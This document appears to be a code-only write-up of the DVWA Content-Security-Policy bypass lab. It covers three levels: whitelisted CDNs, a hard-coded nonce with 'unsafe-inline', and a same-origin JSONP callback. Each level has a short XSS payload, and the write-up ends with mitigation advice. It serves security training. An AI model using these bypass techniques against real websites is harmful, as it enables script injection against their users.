# DVWA - Content Security Policy (CSP) Bypass

## Description

**Vulnerability:** Misconfigured Content-Security-Policy
**Impact:** CSP is a defence-in-depth control against XSS. When the policy trusts attacker-reachable sources (whitelisted CDNs, `unsafe-inline`, a leaked `nonce`, or a JSONP endpoint), it can be bypassed and arbitrary script runs anyway.

Full vulnerable source for each level is in [`./source/`](./source/). *(Code-only writeup — no screenshots.)*

---

## LOW Security Level

The policy whitelists many external domains ([`source/low.php`](./source/low.php)):

```php
$headerCSP = "Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com
              www.toptal.com example.com code.jquery.com ... unpkg.com cdn.jsdelivr.net digi.ninja ;";
```

The form lets you add a `<script src=...>`. Because user-controlled sites (e.g. `pastebin.com`, `jsdelivr`, `unpkg`) are trusted, just host your JS there and include it:

```
https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js
```

The script loads from a whitelisted origin, so CSP allows it.

---

## MEDIUM Security Level

The policy allows `'unsafe-inline'` and a **hard-coded nonce** ([`source/medium.php`](./source/medium.php)):

```php
$headerCSP = "Content-Security-Policy: script-src 'self' 'unsafe-inline'
              'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';";
```

The nonce is static and visible in the source, so an attacker simply reuses it (and `'unsafe-inline'` already defeats the policy). Input is dropped directly into the page:

```html
<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">alert(1)</script>
```

A nonce must be **random per response** — a fixed one is no protection.

---

## HIGH Security Level

A tight policy: `script-src 'self'` only ([`source/high.php`](./source/high.php)):

```php
$headerCSP = "Content-Security-Policy: script-src 'self';";
```

But the page loads code from a same-origin **JSONP** endpoint (`source/jsonp.php`) that reflects a user-supplied `callback`. Since the endpoint is on `'self'`, its output is trusted. Abuse the callback parameter to return attacker JavaScript:

```
source/jsonp.php?callback=alert(document.domain)//
```

A same-origin JSONP/open-redirect endpoint turns a strict `'self'` policy into arbitrary execution.

---

## Mitigation

- Never use `'unsafe-inline'`; use a **per-request random nonce** or strict hashes.
- Whitelist only origins you fully control — not public CDNs that host arbitrary user content.
- Remove JSONP / reflective endpoints from trusted origins.

## Resources

- https://content-security-policy.com/
- https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- https://csp-evaluator.withgoogle.com/
